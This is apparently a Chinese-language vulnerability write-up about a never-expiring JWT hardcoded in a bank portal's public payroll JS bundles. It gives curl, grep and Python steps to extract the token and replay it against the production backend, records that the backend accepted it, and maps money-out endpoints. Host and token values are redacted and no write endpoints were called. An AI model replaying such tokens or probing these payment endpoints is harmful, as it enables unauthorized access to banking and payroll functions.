# OBE haberes / nominas 生产 bundle 硬编码长期 JWT（在线已验证被生产 BFF 接受）

## 结论（一句话）
`/obe/modulos/haberes/` 与 `/obe/modulos/nominas/` 的生产 JS bundle 匿名可下载，其中以
`sessionInfoForCDA='{"authenticated":{"authenticator":"authenticator:jwt","token":"<JWT>"}}'`
硬编码了一枚 HS256 JWT：claims 指向**一家真实企业租户 + 一个真实用户**（企业名/CUIT/用户 doc
均为真实值，此处脱敏），`exp=4132841809`（≈2100-12-18，等同永不过期）。
生产 BFF **只验 HS256 签名、不校验 exp**，本轮在线实测该 token 被直接接受：
匿名 `acceso` 为 401，带 token 为 200；`datos_login` 回显该企业身份。
但同一身份在 haberes 业务库中 `id_persona=0`、`permisos/convenio/cuentas` 全 null，
`lotes` 在 2000–2030 全时间窗返回 `[]`，故**令牌可作企业身份凭据，但本轮未打通数据面/出金面**。

## 前置条件
- 目标为 OBE 企业网银 SPA，模块 API 前缀 `/obe/modulos/<module>/api/v1.0/`。
- 公网可达，**无需任何账号 / Cookie / Authorization**。
- 直连：`curl --noproxy '*'` 或 `python requests.Session().trust_env=False`
  （挂代理会拿到代理页，造成假 200/假 401，这是本类目标最常见的误判）。
- 限速 ≥3s/请求，只发 GET；出金写面（POST/DELETE）须另行授权。

## 第 1 步：匿名下载模块 bundle（chunk 哈希每次构建会变，必须现取）
```bash
BASE=https://<OBE_HOST>
curl -sS --noproxy '*' "$BASE/obe/modulos/haberes/" -o haberes.html
grep -oE 'src="[^"]+\.js"' haberes.html
# 实测：/obe/modulos/haberes/800.<hash>.js → 200, application/javascript, 4,914,748B
curl -sS --noproxy '*' -o b_haberes.js "$BASE/obe/modulos/haberes/800.<hash>.js"

curl -sS --noproxy '*' "$BASE/obe/modulos/nominas/" -o nominas.html
grep -oE 'src="[^"]+\.js"' nominas.html
# 实测：/obe/modulos/nominas/191.<hash>.js → 200, 3,452,651B（同一枚 token）
curl -sS --noproxy '*' -o b_nominas.js "$BASE/obe/modulos/nominas/191.<hash>.js"
```

## 第 2 步：抠出令牌
```bash
grep -oE "sessionInfoForCDA='[^']+'" b_haberes.js | head
grep -oE 'eyJhbGciOiJIUzI1NiJ9\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' b_haberes.js | sort -u
```
bundle 里命中形态（已脱敏）：
```
sessionInfoForCDA='{"authenticated":{"authenticator":"authenticator:jwt","token":"eyJhbGciOiJIUzI1NiJ9.<REDACTED>.<REDACTED>"}}'
```
注意 JS 字面量里的 `\u0022` / `\"` 转义要先还原再当 JSON 解析。

## 第 3 步：解 payload
```python
import base64, json, re
js = open('b_haberes.js','rb').read().decode('utf-8','ignore')
tok = re.search(r'eyJhbGciOiJIUzI1NiJ9\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+', js).group(0)
p = tok.split('.')[1]; p += '=' * (-len(p) % 4)
print(json.loads(base64.urlsafe_b64decode(p)))
```
实测 claims（值已脱敏）：
```json
{
  "cuil": "<REDACTED_CUIL>",
  "usuario": "<REDACTED_USER>",
  "uuidSesion": "<REDACTED_UUID>",
  "cuitEmpresaSeleccionada": "<REDACTED_CUIT>",
  "nombreEmpresaSeleccionada": "<REDACTED_ENTERPRISE>",
  "numeroDocumentoUsuario": "<REDACTED_DOC>",
  "exp": 4132841809
}
```
判据：`exp` 远大于当前时间（≈2100 年）= 长期/永不过期凭据；claims 含真实企业租户选择字段
（empresa + usuario），即这是一枚**企业级**令牌，不是演示账号。

## 第 4 步：鉴权基线（证明数据面要令牌）
```http
GET /obe/modulos/haberes/api/v1.0/acceso HTTP/1.1
Host: <OBE_HOST>
Accept: application/json, text/plain, */*
Referer: https://<OBE_HOST>/obe/
```
实测：
```
HTTP/1.1 401 Unauthorized
Content-Type: application/problem+json
{"estado":"Unauthorized","codigo":"401",
 "errores":[{"codigo":"00004","titulo":"No autenticado",
             "origen":"/obe/modulos/haberes/api/v1.0/acceso"}]}
```

## 第 5 步：模块 BFF 只验签名、不验 exp（旁证）
```http
GET /obe/modulos/haberes/api/v1.0/acceso HTTP/1.1
Host: <OBE_HOST>
Authorization: Bearer <过期的演示 JWT，exp=1708456444>
```
实测：`HTTP/1.1 500`、0 字节 —— **401 消失**，请求进入业务层。
说明鉴权层只做 HS256 签名校验；bundle 内那枚 exp=2100 的令牌因此连 exp 都不用绕过。

## 第 6 步：用生产令牌在线验证（本轮已完成，成功）
```http
GET /obe/modulos/haberes/api/v1.0/acceso HTTP/1.1
Host: <OBE_HOST>
Authorization: Bearer <sessionInfoForCDA 令牌>
accept: application/json
x-canal: OBE
Referer: https://<OBE_HOST>/obe/
```
实测：
```
HTTP/1.1 200
{
  "ventana_horaria_rango": {"desde": 8, "hasta": 20},
  "ventanta_horaria_activa": false,
  "tyc_aceptados": null, "tyc_vigente": null,
  "permisos_habilitados": null, "convenio_valido": null,
  "cuentas_debito_con_permiso": null, "sectores": null,
  "id_persona": 0
}
```
```http
GET /obe/modulos/haberes/api/v1.0/datos_login HTTP/1.1
Host: <OBE_HOST>
Authorization: Bearer <sessionInfoForCDA 令牌>
accept: application/json
```
实测：
```
HTTP/1.1 200
{"id_persona":"14***","cuit":"30***","razon_social":"<REDACTED_ENTERPRISE>",
 "numero_documento_usuario":"30***","nombre_usuario":"<REDACTED_USER>"}
```
判据：同一端点匿名 401 → 带 token 200，且回显内容与 token claims 一致
= **生产鉴权层接受该硬编码令牌**（不只是「公开 JS 泄露一个字符串」）。

## 第 7 步：业务面边界（本轮阴性，重要）
```http
GET /obe/modulos/haberes/api/v1.0/lotes?pagina=1&tamanoPagina=1
    &fechaDesde=2000-01-01&fechaHasta=2030-12-31&incluirConfidenciales=true HTTP/1.1
Authorization: Bearer <sessionInfoForCDA 令牌>
```
实测：`HTTP/1.1 200`，body `[]`（2 字节）。全时间窗、含保密批次、分页=1 均为空。
同时 `acceso` 返回 `id_persona=0`，`permisos_habilitados/convenio_valido/cuentas_debito_con_permiso/sectores` 全 `null`。
判读：
- `datos_login`（身份服务）能回显该用户与企业，但 haberes 业务库未把该身份解析成 persona
  → 令牌通过认证（authentication），未获得该模块授权上下文（authorization）。
- 因此**不能**据此读工资批次、受益人、CBU、金额；`POST /v1.0/alta` 与
  `/v1.0/lotes/{nroLote}/anulacion` 写面可行性未知，本轮按红线未发送。
- 若后续拿到能解析 persona 的企业配置（换模块/换 token/有权限账号），再验证数据面。

## 出金链路端点表（bundle 静态还原，便于后续验证）
haberes 前缀 `/obe/modulos/haberes/api/v1.0/`：
| 方法 | 路径 | 说明 |
|---|---|---|
| GET | acceso | 权限/开关/时间窗总览 |
| GET | datos_login | 登录身份上下文 |
| GET | toggles_habilitados | 功能开关 |
| GET | bancos | 机构表（CBU 归属解析） |
| GET | datos_cuenta/{cbu\|alias} | 按 CBU/alias 反查账户 |
| GET | lotes?pagina=&tamanoPagina=&fechaDesde=&fechaHasta=&incluirConfidenciales= | 批次列表 |
| GET | lotes/{nroLote}/detalle | 批次受益人明细/入账状态 |
| GET | lotes/{nroLote}/descarga-detalle | 批次明细 xls |
| GET | comprobantes/{nroLote}、comprobante/{nroLote}/beneficiario/{cbu} | 回单 |
| POST | **alta** | **出金下单**：账户扣款 + acreditaciones[] 按 CBU 逐笔入账（未发送） |
| POST | **lotes/{nroLote}/anulacion** | **撤批次**（未发送） |
| POST | tyc、validacion_acreditaciones、pagos_similares、excel/desencriptar | 辅助写面（未发送） |

nominas 前缀 `/obe/modulos/nominas/api/v1.0/`：`acceso`、`datos_login`、`sucursales`、`sectores`、
`lotes/plantilla`、`nomina_por_sector?codigoSector=`（只读）；`POST lotes`（新建名册）、
`DELETE eliminar_beneficiario?cbu=&numeroDocumento=&...`（写，未发送）。

旧版面（同一网关）：`/obe/api/haberes/cargarLotePorArchivo`（multipart 上传工资文件）、
`/obe/api/backoffice/franjaHoraria/transferenciasMasivas`、`/obe/api/transferenciasMasivas/validarAcceso`。

## 证伪 / 降级条件
- 换出口 IP / 复测后带 token 的 `acceso` 恢复 401/403 → 「鉴权层接受」不成立，降级为公开 JS 内嵌凭据泄露。
- BFF 补上 exp 校验 → 该 2100 年令牌仍可能通过（未过期），需观察签名/issuer 校验变化。
- 若同一 token 在 `lotes` 返回真实批次 → 阴性结论改写，升级为可读代付数据。

## 失败/误判排查
1. 请求都 200 但 body 是 HTML → 走了代理，改 `--noproxy '*'`。
2. grep 不到 token / 404 → chunk 重新构建哈希变了；从模块入口 HTML 与 main.js 重新取。
3. 401 且 `WWW-Authenticate` 提 issuer/signature → 打错组件或令牌不属于本 host。
4. 不要改 payload 的 usuario/exp：签名层有效，改了必 401；bundle 内无 HS256 密钥，
   不能据此伪造新身份，只能重放既有令牌。
5. 200 但 `id_persona=0` / `lotes=[]` → 不是令牌失效，是该身份无业务 persona；
   不要在 lotes 时间窗/分页上反复消耗请求预算。
6. 令牌是真实凭据，报告/工单里必须脱敏，不要原样贴出。